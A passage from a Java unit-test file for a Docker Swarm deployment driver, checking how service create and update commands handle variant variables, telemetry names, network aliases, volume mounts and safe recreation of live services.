        driver().buildCreateArgv(variantSpec("private"), "dev-qits-gateway", List.of("qits-net"));
    assertTrue(create.containsAll(List.of("--env", "QITS_VARIANT=private")), create.toString());
    assertTrue(create.contains("QITS_APPLICATION=qits-gateway"), create.toString());

    List<String> update = driver().buildUpdateArgv(variantSpec("private"), "dev-qits-gateway");
    assertTrue(
        update.containsAll(List.of("--env-add", "QITS_VARIANT=private")), update.toString());
  }

  @Test
  void aMainDeploymentCarriesNoVariantVariableAtAll() {
    // Not an empty one: the main deployment's argv is exactly what it was before variants existed.
    List<String> create =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    List<String> update = driver().buildUpdateArgv(spec(), "dev-qits-gateway");
    for (List<String> argv : List.of(create, update)) {
      assertTrue(
          argv.stream().noneMatch(argument -> argument.startsWith("QITS_VARIANT")),
          argv.toString());
    }
  }

  @Test
  void aVariantsUpdateKeepsItsVariantVariable() {
    // QITS_VARIANT is deployer-owned like QITS_APPLICATION: the update diff never removes it.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_ENVIRONMENT=dev\nQITS_APPLICATION=qits-gateway\nQITS_VARIANT=private\n"));

    List<String> argv = driver.buildUpdateArgv(variantSpec("private"), "dev-qits-gateway");

    assertFalse(argv.contains("--env-rm"), argv.toString());
    assertTrue(argv.containsAll(List.of("--env-add", "QITS_VARIANT=private")), argv.toString());
  }

  @Test
  void aMainDeploymentsTelemetryIsNamedAfterItsOwnApplication() {
    // qits-2054: the deployer names every service's telemetry after its deployed application, in
    // its own pair of variables beside OTEL_RESOURCE_ATTRIBUTES — see DeployedIdentity for why a
    // fourth service.name= entry in that list would be overridden by Quarkus' build-time stamp.
    List<String> create = driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(create.contains("OTEL_SERVICE_NAME=qits-gateway"), create.toString());
    assertTrue(create.contains("QUARKUS_OTEL_SERVICE_NAME=qits-gateway"), create.toString());
  }

  @Test
  void aVariantsTelemetryIsNamedAfterTheVariantsOwnApplicationNeverTheMainOne() {
    // qits-2054: a deployment variant such as qits-edge-private runs its MAIN application's image
    // (qits-edge's), but it is registered and deployed under its OWN application name. Before this
    // fix the container never learned a service.name of its own, so its telemetry exported under
    // whatever the image's quarkus.application.name happened to be — qits-edge's, not
    // qits-edge-private's.
    DeploymentDriver.ServiceSpec variant = variantSpec("qits-edge-private", "private");

    List<String> create = driver().buildCreateArgv(variant, "dev-qits-edge-private", List.of("qits-net"));
    assertTrue(create.contains("OTEL_SERVICE_NAME=qits-edge-private"), create.toString());
    assertTrue(create.contains("QUARKUS_OTEL_SERVICE_NAME=qits-edge-private"), create.toString());

    List<String> update = driver().buildUpdateArgv(variant, "dev-qits-edge-private");
    assertTrue(
        update.containsAll(List.of("--env-add", "OTEL_SERVICE_NAME=qits-edge-private")),
        update.toString());
    assertTrue(
        update.containsAll(List.of("--env-add", "QUARKUS_OTEL_SERVICE_NAME=qits-edge-private")),
        update.toString());
  }

  @Test
  void anUpdateNeverRemovesTheServiceNameVariablesOffALiveService() {
    // OTEL_SERVICE_NAME/QUARKUS_OTEL_SERVICE_NAME are deployer-owned like the resource-attribute
    // pair: config states neither, so without membership in DEPLOYER_OWN_VARIABLES the update diff
    // would --env-rm both off a live service on its very next deployment.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QITS_ENVIRONMENT=dev\n"
                + "QITS_APPLICATION=qits-gateway\n"
                + "OTEL_SERVICE_NAME=qits-gateway\n"
                + "QUARKUS_OTEL_SERVICE_NAME=qits-gateway\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(argv.contains("--env-rm"), argv.toString());
  }

  @Test
  void anEnvironmentTeardownReapsByTheEnvironmentLabelAndNothingElse() {
    // The reader that moved with the label, twice.
    //
    // It used to demand `qits.platform.deployments.target=environment` beside the environment id,
    // and the second filter was load-bearing for exactly as long as the plane existed: a platform
    // service carried a tier's environment label while serving every tier, so tearing down the
    // designated environment would have taken qits-platform-idp, the deployer and the rest of the
    // plane down with it. That is why the test was called
    // `anEnvironmentTeardownReapsThatTiersServicesAndNotThePlaneRunningInIt`.
    //
    // There is no service that serves a tier it does not belong to any more, so the environment
    // label is the whole question again — and the target label is not merely unnecessary, it is
    // UNWRITTEN (see the create argv above), which is what makes the second filter dangerous rather
    // than redundant: a filter on a label nothing emits matches nothing, and a teardown that
    // silently reaps zero services is an environment that never goes away.
    SwarmDeploymentDriver driver = driver();
    cli.script("service ls", result(0, ""));

    driver.removeEnvironmentContainers("env-id");

    List<String> listed = cli.matching("service ls");
    assertTrue(
        listed.contains("label=qits.platform.deployments.environment=env-id"), listed.toString());
    assertEquals(
        1,
        listed.stream().filter("--filter"::equals).count(),
        "one filter, and it is the environment's: " + listed);
    assertTrue(
        listed.stream().noneMatch(argument -> argument.contains("deployments.target")),
        "nothing filters on a plane that no service is labelled with: " + listed);
  }

  /** Every {@code --network} and the element behind it, in order — the membership as declared. */
  private static List<String> networkArguments(List<String> argv) {
    List<String> arguments = new ArrayList<>();
    for (int index = 0; index < argv.size() - 1; index++) {
      if ("--network".equals(argv.get(index))) {
        arguments.add(argv.get(index));
        arguments.add(argv.get(index + 1));
      }
    }
    return arguments;
  }

  @Test
  void aDeclaredAliasRidesTheSharedNetworksAttachmentAndNoOthers() {
    // The edge carries the platform's vhost names, and docker's embedded DNS cannot synthesize a
    // *.localhost — so those names resolve only as aliases of the edge's attachment to the network
    // every service joins. Any OTHER network in the membership keeps the short form, because an
    // alias is an address and the address has to live where the platform's names are resolved.
    //
    // The second network used to be spelled `qits-platform` here, and it cannot be any more: that
    // overlay was the plane's own and went with the plane. `qits-env-dev` stands in its place — the
    // bundle overlay the state machine still computes and the spec still declares, and which
    // `collapse` drops before a real deployment ever reaches this method. That is not a cheat: this
    // test drives buildCreateArgv directly with a membership of its own precisely so the "only the
    // shared network carries aliases" rule is pinned as a rule rather than as an accident of there
    // happening to be one network left to attach to.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                    "registry.dev.localhost",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[1]",
                    "mirror.dev.localhost"));

    List<String> argv =
        driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net", "qits-env-dev"));

    assertTrue(
        argv.containsAll(
            List.of(
                "--network", "name=qits-net,alias=registry.dev.localhost,alias=mirror.dev.localhost")),
        argv.toString());
    assertTrue(argv.containsAll(List.of("--network", "qits-env-dev")), argv.toString());
    assertEquals(2, argv.stream().filter("--network"::equals).count(), argv.toString());
    assertEquals(IMAGE, argv.get(argv.size() - 1));
  }

  @Test
  void aServiceWithNoAliasesGetsTheShortFormItAlwaysGot() {
    // The pin: `--network <net>` and `--network name=<net>` mean the same thing to swarm, and only
    // one of them is what every service on this platform was created with.
    List<String> argv =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net", "qits-env-dev"));

    assertEquals(
        List.of("--network", "qits-net", "--network", "qits-env-dev"),
        networkArguments(argv),
        argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("name=")), argv.toString());
  }

  @Test
  void theTierQualifiedNameIsTheServicesOwnNameNowSoNothingDerivesAnAliasFromIt() {
    // This test was `aPlatformServiceAnswersToItsBareNameANDToTheTierQualifiedOne`, and it held the
    // ADDITIVE first half of the plane's deletion: a platform service kept its bare `qits-gateway`
    // name and was granted `dev-qits-gateway` as an extra alias on the shared network, so that a
    // dialer could move onto the qualified name one at a time while the bare one went on answering.
    // That staging existed because a swarm service's NAME is its address and swarm cannot rename
    // one — flipping the derivation in a single change would have created dev-qits-gateway BESIDE
    // the qits-gateway that was serving and left every peer dialling a name nothing answers to.
    //
    // The plane is deleted and that cutover is finished: the qualified name is the service's own
    // NAME. So the derivation that used to produce an extra alias could only ever produce an alias
    // equal to the name — which is a line swarm has no use for — and `aliasesOf` therefore answers
    // with deployment config's list and nothing else. An application that declares none gets the
    // byte-identical SHORT form, which is what this now pins.
    List<String> argv =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(argv.containsAll(List.of("--name", "dev-qits-gateway")), argv.toString());
    assertEquals(
        List.of("--network", "qits-net"),
        networkArguments(argv),
        "no name=...,alias=... attachment, because there is nothing left to derive: " + argv);
  }

  @Test
  void configDeclaredAliasesAreTheWholeOfWhatIsEmittedAndInConfigsOwnOrder() {
    // This was `aPlatformServicesDerivedAliasComesAFTERTheOnesConfigDeclared`, and what it pinned
    // was a POSITION: config's own aliases kept the order and the place they always had, and the
    // derived tier-qualified one was appended after them rather than reshuffling the list. There is
    // no derived alias any more — the qualified name is the service's name — so the position claim
    // has nothing to be about, and what survives is the stronger statement underneath it: what a
    // service answers to beyond its own name is deployment config's declaration, all of it, in the
    // order config declared it, and nothing else joins the list.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                    "registry.dev.localhost",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[1]",
                    "mirror.dev.localhost"));

    List<String> argv =
        driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(
        List.of("--network", "name=qits-net,alias=registry.dev.localhost,alias=mirror.dev.localhost"),
        networkArguments(argv),
        "config's two, in config's order, and no third: " + argv);
  }

  @Test
  void aServiceThatDeclaresNoAliasInConfigEmitsNoAliasAtAll() {
    // The absence, asserted across the whole argv rather than only at the attachment — this was
    // `anEnvironmentServiceGainsNothingBecauseTheQualifiedNameIsAlreadyItsOwn`, and the reasoning
    // it carried is now the universal one rather than the environment plane's half of a pair: a
    // service is NAMED dev-qits-gateway, so an alias derived from the tier and the application
    // would be the name it already holds, and swarm has no use for that line. Nothing derives one,
    // so nothing anywhere in the argv says `alias=`.
    List<String> argv =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net", "qits-env-dev"));

    assertTrue(
        argv.stream().noneMatch(argument -> argument.contains("alias=")), argv.toString());
    assertEquals(
        List.of("--network", "qits-net", "--network", "qits-env-dev"),
        networkArguments(argv),
        argv.toString());
  }

  @Test
  void anApplicationThatDeclaresNoAliasAndHasNoSharedNetworkIsDEPLOYEDRatherThanRefused() {
    // This was `aPlatformServiceWithNoSharedNetworkIsDEPLOYEDRatherThanRefused`, and the asymmetry
    // it protected was between a DERIVED alias and a DECLARED one: the derived tier-qualified name
    // was nobody's request — the bare service name already covered it — so with no shared network
    // to hold it, it was dropped rather than refused, and a change meant to be additive could not
    // turn a working platform deployment into a failing one.
    //
    // The derived alias does not exist any more, so that exact asymmetry is unexpressible. The
    // claim that survives is the half that was always the real one: an application declaring NO
    // aliases has nothing that needs a shared network, so an install without one deploys it. The
    // refusal is still the answer for a DECLARED alias with nowhere to live, and the neighbouring
    // `aliasesWithNoSharedNetworkToHoldThemRefuseTheDeployment` is what keeps holding that.
    SwarmDeploymentDriver driver = driver();
    driver.flatNetwork = "";

    List<String> argv =
        driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-env-dev"));

    assertEquals(List.of("--network", "qits-env-dev"), networkArguments(argv), argv.toString());
  }

  @Test
  void aliasesWithNoSharedNetworkToHoldThemRefuseTheDeployment() {
    // The publish-with-an-ip stance: a name asked for and quietly not registered is a peer
    // resolving nothing, hours later and somewhere else.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    driver.flatNetwork = "";

    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-env-dev")));
  }

  @Test
  void anUpdateStatesNoNetworkSoItStatesNoAliasEither() {
    // Swarm has no add-an-alias: an attachment is restated whole, and --network-add of a network
    // the service is already on is an error. Changing an alias is network-rm/network-add by hand,
    // or a service rm and a redeploy — never a deployment.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("--network")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.contains("alias=")), argv.toString());
    assertTrue(
        argv.stream().noneMatch(argument -> argument.contains("registry.dev.localhost")),
        argv.toString());
  }

  @Test
  void aServiceThatExistsIsUpdatedInPlaceAndKeepsWhatItWasCreatedWith() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(0, "svc123"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service create").isEmpty(), "no second service beside the first");
    List<String> update = cli.matching("service update");
    assertEquals(List.of("docker", "service", "update", "--detach"), update.subList(0, 4));
    assertTrue(update.containsAll(List.of("--image", IMAGE)));
    assertEquals("dev-qits-gateway", update.get(update.size() - 1), "the service is the last token");
    // Mounts, networks and published ports are the create's and stay the create's: an update states
    // what changes, and re-stating a mount would append a second copy of it.
    assertTrue(update.stream().noneMatch(argument -> argument.equals("--network")), update.toString());
    assertTrue(update.stream().noneMatch(argument -> argument.startsWith("--mount")), update.toString());
    // What a deployment does change: the image, the identity it stamps, and the policy it runs under.
    assertTrue(update.containsAll(List.of("--label-add", "qits.platform.deployments.deployment=dep-id")));
    assertTrue(update.contains("--container-label-add"));
    assertTrue(update.containsAll(List.of("--update-order", "start-first")));
    assertTrue(update.containsAll(List.of("--rollback-order", "start-first")), update.toString());
    assertTrue(update.containsAll(List.of("--update-failure-action", "rollback")));
    assertTrue(update.containsAll(List.of("--stop-grace-period", "30s")));
    assertTrue(update.contains("--env-add"));
    // Unconditional, same as the create: a service created before this flag shipped converges onto
    // an init PID 1 on its next deployment, with no `service rm` needed (qits-1066).
    assertTrue(update.contains("--init"), update.toString());
  }

  @Test
  void aDeclaredVolumeIsMountedByTheCreateAndReadOnlySurvives() {
    // What the repository declared in `volumes:`, with the names already derived one layer up.
    // type=volume is not a default here: this grammar has no host bind in it, so a declared mount
    // can only ever be a named volume.
    List<String> argv =
        driver()
            .buildCreateArgv(
                spec(
                    List.of(
                        new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false),
                        new DeploymentDriver.VolumeMount("qits_shared_m2", "/m2", true))),
                "dev-qits-gateway",
                List.of("qits-net"));

    assertTrue(
        argv.containsAll(List.of("--mount", "type=volume,source=qits-gateway-data,target=/data")),
        argv.toString());
    assertTrue(
        argv.containsAll(List.of("--mount", "type=volume,source=qits_shared_m2,target=/m2,readonly")),
        argv.toString());
  }

  @Test
  void aDeclaredVolumeAndAConfigMountForOneTargetRenderExactlyOneFlag() {
    // THE MIGRATION STEP. Every application with a volume today gets it from deployment config, so
    // the release that starts declaring one has both statements live at once — and two --mounts for
    // one target is not a duplicate swarm tolerates, it is a `service create` that fails outright.
    // The declaration wins and the config mount for that target is dropped, which is what makes the
    // declaration land and be provably inert while bootstrap still supplies the same value.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]",
                    "volume:qits-gateway-data:/data",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[1]",
                    "bind:/var/run/docker.sock:/var/run/docker.sock"));

    List<String> argv =
        driver.buildCreateArgv(
            spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))),
            "dev-qits-gateway",
            List.of("qits-net"));

    assertEquals(
        1,
        argv.stream().filter(argument -> argument.contains("target=/data")).count(),
        "one target, one --mount: " + argv);
    assertTrue(
        argv.containsAll(List.of("--mount", "type=volume,source=qits-gateway-data,target=/data")),
        argv.toString());
    // What config states about a target the repository did NOT declare is untouched — the host bind
    // in particular, which is the half of this family that stays deployment config forever.
    assertTrue(
        argv.containsAll(
            List.of("--mount", "type=bind,source=/var/run/docker.sock,target=/var/run/docker.sock")),
        argv.toString());
  }

  @Test
  void aDeclaredVolumeMissingFromTheLiveServiceIsRemovedAndCreatedAgain() {
    // A service update cannot add a mount — swarm has no flag for it and buildUpdateArgv states
    // none — so a volume a repository has just started declaring reaches a running service by
    // exactly one route. Without this the declaration would be permanently unhonoured while every
    // deployment went green.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "some-other-volume|/elsewhere\n"));

    DeploymentDriver.ApplyResult applied =
        driver.apply(spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service update").isEmpty(), "an update could never carry the mount");
    assertEquals(
        List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    List<String> created = cli.matching("service create");
    assertTrue(
        created.containsAll(
            List.of("--mount", "type=volume,source=qits-gateway-data,target=/data")),
        created.toString());
    // …and the mount the live service already had, which config still states, is not lost: it is
    // rendered from the extras exactly as it always was.
    assertTrue(cli.count("ps --quiet") > 0, "the task is waited out before the successor starts");
  }

  @Test
  void aLiveServiceWithConfigMountsAndNoDeclarationsIsUPDATEDANDNOTRECREATED() {
    // THIS IS THE TEST THAT PROTECTS THE ESTATE — do not delete it. Every service running today
    // carries extras-supplied mounts and declares none of them. A symmetric "the two sets differ"
    // comparison would read that as a shape change and remove and recreate every service on the
    // platform on its next deployment, each losing its writable layer. The rule is one-directional:
    // only a DECLARED volume that is missing is a reason to create, and an application that
    // declares nothing spends no inspect and takes the update path untouched.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "ContainerSpec.Mounts",
        result(0, "qits-gateway-data|/data\n/var/run/docker.sock|/var/run/docker.sock\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "nothing is ever recreated to REMOVE a mount");
    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), "the ordinary update path, untouched");
    // One read, and it is the update's own retired-mount question (qits-2266), not the volume
    // question: an application that declares no volume is still not asked about THAT. Neither
    // live mount is retired, so neither is removed.
    assertEquals(
        1,
        cli.count("ContainerSpec.Mounts"),
        "only the retired-mount read: the declared-volume question is never asked");
    assertFalse(update.contains("--mount-rm"), update.toString());
  }

  @Test
  void aLiveRetiredConfigMountIsRemovedByTheUpdate() {
    // qits-2266: the bootstrap seed stack's docker-config volume at /work/config, which nothing
    // declares any more and an in-place update would otherwise carry forever.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "ContainerSpec.Mounts",
        result(0, "qits-deployments-config|/work/config\nqits-gateway-data|/data\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "an update, not a recreate");
    List<String> update = cli.matching("service update");
    assertEquals(List.of("docker", "service", "update", "--detach"), update.subList(0, 4));
    assertTrue(update.containsAll(List.of("--mount-rm", "/work/config")), update.toString());
    assertEquals(
        1, update.stream().filter("--mount-rm"::equals).count(), "/data is kept: " + update);
    assertEquals("dev-qits-gateway", update.get(update.size() - 1), "the service is the last token");
  }

  @Test
  void theDeployersOwnSelfUpdateAlsoDropsTheRetiredConfigMount() {
    // The seed-era volume sits on the deployer too, and the self-update is the only update it gets.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("--format {{.ID}}", result(0, "svc123"));
    cli.script("Config.Labels", result(0, "qits_dev-qits-gateway"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-deployments-config|/work/config\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertTrue(update.containsAll(List.of("--mount-rm", "/work/config")), update.toString());
    assertEquals("qits_dev-qits-gateway", update.get(update.size() - 1));
  }

  @Test
  void aRetiredTargetSomethingStillMountsIsKept() {
    // A declared volume at the target...
    SwarmDeploymentDriver driver = driver();
    cli.script("ContainerSpec.Mounts", result(0, "qits-gateway-config|/work/config\n"));
    List<String> declared =
        driver.buildUpdateArgv(
            spec(
                List.of(
                    new DeploymentDriver.VolumeMount("qits-gateway-config", "/work/config", false))),
            "dev-qits-gateway");
    assertFalse(declared.contains("--mount-rm"), declared.toString());

    // ...or a mount deployment config still states there.
    SwarmDeploymentDriver configured =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]",
                "bind:/srv/gateway-config:/work/config"));
    cli.script("ContainerSpec.Mounts", result(0, "/srv/gateway-config|/work/config\n"));
    List<String> argv = configured.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertFalse(argv.contains("--mount-rm"), argv.toString());
  }

  @Test
  void anUndeclaredLiveMountElsewhereIsNeverRemoved() {
    // The rule names targets; it is not the symmetric diff that would be an estate-wide outage.
    SwarmDeploymentDriver driver = driver();
    cli.script("ContainerSpec.Mounts", result(0, "qits-projects-data|/data\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(argv.contains("--mount-rm"), argv.toString());
    assertEquals(
        List.of(), SwarmDeploymentDriver.retiredMountRemovals(List.of("qits-projects-data|/data"), Set.of()));
  }

  @Test
  void aMountReadThatCannotAnswerRemovesNothing() {
    SwarmDeploymentDriver driver = driver();
    cli.script("ContainerSpec.Mounts", result(1, "Error: No such service"));
    List<String> failed = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertFalse(failed.contains("--mount-rm"), failed.toString());

    cli.script("ContainerSpec.Mounts", result(0, ""));
    List<String> empty = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertFalse(empty.contains("--mount-rm"), empty.toString());
  }

  @Test
  void retiredMountRemovalsIsTheRetiredSetMinusWhatIsStated() {
    List<String> live =
        List.of("qits-deployments-config|/work/config", "qits-gateway-data|/data", "");
    assertEquals(
        List.of("/work/config"), SwarmDeploymentDriver.retiredMountRemovals(live, Set.of("/data")));
    assertEquals(
        List.of(), SwarmDeploymentDriver.retiredMountRemovals(live, Set.of("/work/config")));
  }

  @Test
  void aDeclaredVolumeTheLiveServiceAlreadyHasIsAnOrdinaryUpdate() {
    // The state every migrated application settles into: the declaration and the config entry say
    // the same thing, the live service already carries it, and a deployment is a deployment.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-gateway-data|/data\n"));

    driver.apply(spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))));

    assertTrue(cli.matching("service rm").isEmpty());
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void theSameTargetFedByAnotherVolumeIsNotThisVolume() {
    // Matching on the target alone would call the declaration satisfied by whatever happens to be
    // mounted there — the application's storage under the name it had before, or somebody else's —
    // and the declared volume would never arrive.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "an-older-name|/data\n"));

    driver.apply(spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))));

    assertFalse(cli.matching("service rm").isEmpty(), "the declared volume is still missing");
  }

  @Test
  void anInspectThatCannotAnswerRecreatesNothing() {
    // The env diff's stance, one step more strictly: that one risks carrying a stale variable for
    // one more deployment, and this one risks destroying a running service over a CLI call that
    // failed. The next deployment asks again.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(1, "Error: No such service"));

    driver.apply(spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))));

    assertTrue(cli.matching("service rm").isEmpty(), "a failed inspect is never a reason to remove");
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void theDeployersOwnServiceIsNeverRemovedToGiveItAVolume() {
    // A self-update is handed to the swarm manager precisely because neither instance can arbitrate
    // its own succession. Removing the service this process answers on would leave nothing to
    // create the successor — the scale-to-zero stance, for the same reason.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("task-container-id");
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    cli.script("--format {{.ID}}", result(0, "svc123"));
    cli.script("ContainerSpec.Mounts", result(0, ""));

    DeploymentDriver.ApplyResult applied =
        driver.apply(spec(List.of(new DeploymentDriver.VolumeMount("qits-gateway-data", "/data", false))));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "never its own service");
  }

  @Test
  void aDeclaredAliasMissingFromTheLiveServiceIsRemovedAndCreatedAgain() {
    // THE LEVER THAT MAKES A DECLARED ALIAS REACH THE FLEET. buildUpdateArgv states no networks, an
    // attachment is restated whole or not at all, and swarm has no add-an-alias — so an alias
    // reaches a service that is ALREADY RUNNING by exactly one route: a `service rm` and a create.
    //
    // What drove the arm here used to be the DERIVED alias — the environment-qualified name a
    // platform service was granted beside its bare one. Measured on the estate before it landed:
    // qits-platform-idp resolved and dev-qits-platform-idp did not, after two deployments carrying
    // the declaration. That derivation is gone with the plane (the qualified name is the service's
    // own name now), so the arm is exercised where it still has work to do: an alias deployment
    // config DECLARES. The mechanism is the one thing that did not change, and it must not rot just
    // because its first customer was retired.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service update").isEmpty(), "an update could never carry the alias");
    assertEquals(List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    List<String> created = cli.matching("service create");
    // The NAME is the wire alias and is untouched by any of this; what the recreate is FOR is the
    // attachment, which is the one thing a `service update` can never restate.
    assertTrue(created.containsAll(List.of("--name", "dev-qits-gateway")), created.toString());
    assertTrue(created.contains("name=qits-net,alias=registry.dev.localhost"), created.toString());
    assertTrue(cli.count("ps --quiet") > 0, "the task is waited out before the successor starts");
  }

  @Test
  void aDeclaredAliasTheLiveServiceAlreadyAnswersToIsAnOrdinaryUpdate() {
    // What a service settles into after its one recreate: the declaration and the live attachment
    // say the same thing, and a deployment is a deployment. This is what stops the arm above from
    // recreating the same service on every deployment forever. It read the derived platform alias
    // before the plane was deleted and reads a config-declared one now — the same claim about the
    // same comparison, off the only kind of alias that still exists.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(0, "registry.dev.localhost\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "it recreates once, not every time");
    assertFalse(cli.matching("service update").isEmpty(), "the ordinary update path, untouched");
  }

  @Test
  void aLiveServiceWithAliasesAndNoDeclarationsIsUPDATEDANDNOTRECREATED() {
    // THIS IS THE TEST THAT PROTECTS THE ESTATE — do not delete it. It is the alias twin of
    // aLiveServiceWithConfigMountsAndNoDeclarationsIsUPDATEDANDNOTRECREATED and it protects the
    // same thing: the rule is one-directional. Only a DECLARED alias that is MISSING is a reason to
    // recreate. An alias the live service carries that nothing declares is none, and a symmetric
    // "the two sets differ" comparison would remove and recreate services across the platform on
    // their next deployment, each losing its writable layer for nothing anybody asked for.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "TaskTemplate.Networks",
        result(0, "registry.dev.localhost\nan-alias-an-operator-added-by-hand\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
